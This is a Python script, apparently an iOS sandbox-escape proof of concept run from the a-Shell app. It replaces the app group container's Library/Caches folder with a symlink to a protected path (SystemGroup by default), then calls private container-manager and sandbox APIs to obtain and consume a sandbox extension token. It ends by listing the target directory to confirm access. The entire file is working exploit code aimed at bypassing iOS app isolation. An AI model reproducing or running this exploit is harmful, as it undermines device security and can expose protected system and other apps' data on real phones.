#!/usr/bin/env python3
# wqfiles_port.py v6 — bỏ Foundation/objc, chỉ C API, test container_copy_from_path
import ctypes, os, sys, shutil, plistlib, faulthandler
faulthandler.enable()

GROUP_UUID_FALLBACK = "92AF9389-16DE-4834-9D32-9B32AB0F8639"
APPGROUP_BASE = "/private/var/mobile/Containers/Shared/AppGroup"

def sysctl_str(name):
    libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
    libc.sysctlbyname.argtypes = [ctypes.c_char_p, ctypes.c_void_p, ctypes.POINTER(ctypes.c_size_t), ctypes.c_void_p, ctypes.c_size_t]
    size = ctypes.c_size_t(0)
    libc.sysctlbyname(name.encode(), None, ctypes.byref(size), None, 0)
    buf = ctypes.create_string_buffer(size.value)
    libc.sysctlbyname(name.encode(), buf, ctypes.byref(size), None, 0)
    return buf.value.decode(errors="ignore")

def find_group_container():
    try:
        entries = os.listdir(APPGROUP_BASE)
        print(f"[+] listdir {APPGROUP_BASE}: {len(entries)} entry")
        for e in entries:
            meta = os.path.join(APPGROUP_BASE, e, ".com.apple.mobile_container_manager.metadata.plist")
            if os.path.exists(meta):
                try:
                    with open(meta, "rb") as f:
                        d = plistlib.load(f)
                    gid = d.get("MCMMetadataIdentifier")
                    if gid == "group.AsheKube.a-Shell":
                        print(f"[+] tìm thấy group: {gid} -> {e}")
                        return os.path.join(APPGROUP_BASE, e)
                except Exception:
                    pass
    except Exception as e:
        print(f"[!] listdir {APPGROUP_BASE}: {e}")
    return None

def main():
    target = sys.argv[1] if len(sys.argv) > 1 else "/private/var/mobile/Containers/Shared/SystemGroup"
    print("=== WQFiles port v6 ===")
    print(f"target: {target}")
    try:
        print(f"iOS: {sysctl_str('kern.osproductversion')} build {sysctl_str('kern.osversion')}")
    except Exception as e:
        print(f"[!] sysctl: {e}")

    cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")

    cm.container_copy_from_path.restype = ctypes.c_void_p
    cm.container_copy_from_path.argtypes = [ctypes.c_char_p]
    cm.container_copy_sandbox_token.restype = ctypes.c_char_p
    cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    cm.container_copy_path.restype = ctypes.c_char_p
    cm.container_copy_path.argtypes = [ctypes.c_void_p]
    cm.container_get_path.restype = ctypes.c_char_p
    cm.container_get_path.argtypes = [ctypes.c_void_p]
    sb.sandbox_extension_consume.restype = ctypes.c_int64
    sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]

    # 1. Xác định group container
    group_container = find_group_container()
    if not group_container:
        fallback = os.path.join(APPGROUP_BASE, GROUP_UUID_FALLBACK)
        if os.path.exists(fallback):
            print(f"[+] dùng fallback UUID: {fallback}")
            group_container = fallback
        else:
            print(f"[!] Không tìm thấy group container. Thử hardcode: {fallback}")
            sys.exit(1)
    print(f"[+] group_container: {group_container}")

    # 2. Symlink Library/Caches -> target
    caches = os.path.join(group_container, "Library", "Caches")
    print(f"\n[*] Symlink: {caches} -> {target}")
    try:
        if os.path.islink(caches):
            os.unlink(caches)
            print("    (xóa symlink cũ)")
        elif os.path.isdir(caches):
            shutil.rmtree(caches)
        elif os.path.exists(caches):
            os.unlink(caches)
        os.makedirs(os.path.join(group_container, "Library"), exist_ok=True)
        os.symlink(target, caches)
        print("[+] symlink OK")
    except Exception as e:
        print(f"[!] symlink failed: {e}")
        sys.exit(2)

    # 3. Test container_copy_from_path trên các path
    test_paths = [
        ("caches_symlink", caches),
        ("target_direct", target),
        ("group_container", group_container),
        ("group_library", os.path.join(group_container, "Library")),
    ]
    token = None
    handle = -1
    for label, path in test_paths:
        print(f"\n[*] container_copy_from_path({label}: {path})")
        try:
            c = cm.container_copy_from_path(path.encode())
            print(f"    container: {c}")
            if not c:
                continue
            try:
                gp = cm.container_get_path(c)
                print(f"    get_path: {gp}")
            except Exception as e:
                print(f"    get_path lỗi: {e}")
            try:
                cp = cm.container_copy_path(c)
                print(f"    copy_path: {cp}")
            except Exception as e:
                print(f"    copy_path lỗi: {e}")
            tok = cm.container_copy_sandbox_token(c)
            print(f"    token: {tok[:80] if tok else None}")
            if tok:
                token = tok
                handle = sb.sandbox_extension_consume(tok)
                print(f"    handle: {handle}")
                if handle >= 0:
                    break
        except Exception as e:
            print(f"    lỗi: {e}")

    if not token:
        print("\n[!] Không lấy được token qua nhánh nào")
    else:
        print(f"\n[+] Token cuối: {token[:80]!r}...")
        print(f"[+] handle: {handle}")

    # 4. Test truy cập target
    print(f"\n[*] Kiểm tra truy cập: {target}")
    try:
        items = os.listdir(target)
        print(f"[+] THÀNH CÔNG: {len(items)} mục")
        for it in items[:10]:
            print(f"  {it}")
    except Exception as e:
        print(f"[!] Không truy cập được: {e}")

if __name__ == "__main__":
    main()
